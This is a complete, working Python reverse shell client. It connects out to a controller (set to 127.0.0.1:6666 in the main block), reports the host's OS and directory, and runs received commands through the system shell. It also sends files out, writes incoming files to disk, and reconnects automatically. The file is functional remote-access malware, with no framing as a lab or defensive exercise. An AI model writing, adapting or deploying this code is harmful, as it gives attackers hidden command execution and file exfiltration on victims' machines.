import socket
import subprocess
import os
import platform
import time

def execute_command(command):
    """Execute a single command and return output"""
    if command.startswith('cd '):
        try:
            os.chdir(command[3:].strip())
            return f"Directory: {os.getcwd()}\n"
        except Exception as e:
            return f"cd error: {str(e)}\n"
    
    try:
        if platform.system() == 'Windows':
            result = subprocess.run(
                command, shell=True, capture_output=True,
                text=True, timeout=30
            )
        else:
            result = subprocess.run(
                ['/bin/sh', '-c', command],
                capture_output=True, text=True, timeout=30
            )
        
        output = result.stdout + result.stderr
        return output if output else "[*] Done\n"
        
    except subprocess.TimeoutExpired:
        return "[!] Command timeout\n"
    except Exception as e:
        return f"[!] Error: {str(e)}\n"

def reverse_shell(server_ip, server_port, retry_delay=5):
    """Main reverse shell with auto-reconnect"""
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((server_ip, server_port))
            
            # Send connection banner
            banner = f"{platform.system()} | {os.getcwd()}\n"
            sock.send(banner.encode('utf-8'))
            
            # Command loop
            while True:
                command = sock.recv(4096).decode('utf-8').strip()
                print(command)
                if not command or command.lower() in ['exit', 'quit']:
                    break

                # Handle file upload (server -> client)
                if command.startswith('UPLOAD|'):
                    handle_upload(sock)
                    continue
                
                # Handle file download (client -> server)
                if command.startswith('DOWNLOAD|'):
                    filepath = command.split('|')[1]
                    handle_download(sock, filepath)
                    continue
                
                # Handle download ready signal
                if command == 'DOWNLOAD_READY':
                    continue
                
                output = execute_command(command)
                sock.send(output.encode('utf-8', errors='ignore'))
            
            sock.close()
            break
            
        except Exception:
            time.sleep(retry_delay)

def handle_upload(client_socket):
    """Receive file from server"""
    try:
        # Receive metadata
        metadata = client_socket.recv(1024).decode('utf-8').strip()
        
        if not metadata.startswith("UPLOAD|"):
            return
        
        parts = metadata.split('|')
        filename = parts[1]
        filesize = int(parts[2])
        
        # Send acknowledgment
        client_socket.send(b'READY')
        
        # Receive file data
        received = 0
        with open(filename, 'wb') as f:
            while received < filesize:
                chunk_size = min(4096, filesize - received)
                chunk = client_socket.recv(chunk_size)
                if not chunk:
                    break
                f.write(chunk)
                received += len(chunk)
        
        # Send completion confirmation
        client_socket.send(b'COMPLETE')
        return True
        
    except Exception as e:
        client_socket.send(f"ERROR|{str(e)}".encode('utf-8'))
        return False

def handle_download(client_socket, filepath):
    """Send file to server"""
    try:
        if not os.path.exists(filepath):
            error_msg = f"ERROR|File not found: {filepath}"
            client_socket.send(error_msg.encode('utf-8') + b'\n')
            return False
        
        filesize = os.path.getsize(filepath)
        filename = os.path.basename(filepath)
        
        # Send metadata
        metadata = f"DOWNLOAD|{filename}|{filesize}"
        client_socket.send(metadata.encode('utf-8') + b'\n')
        
        # Wait for acknowledgment
        ack = client_socket.recv(1024).decode('utf-8').strip()
        if ack != "READY":
            return False
        
        # Send file data
        sent = 0
        with open(filepath, 'rb') as f:
            while sent < filesize:
                chunk = f.read(4096)
                if not chunk:
                    break
                client_socket.send(chunk)
                sent += len(chunk)
        
        # Wait for completion confirmation
        confirm = client_socket.recv(1024).decode('utf-8').strip()
        return confirm == "COMPLETE"
        
    except Exception as e:
        error_msg = f"ERROR|{str(e)}"
        client_socket.send(error_msg.encode('utf-8') + b'\n')
        return False
    
if __name__ == "__main__":
    reverse_shell("127.0.0.1", 6666)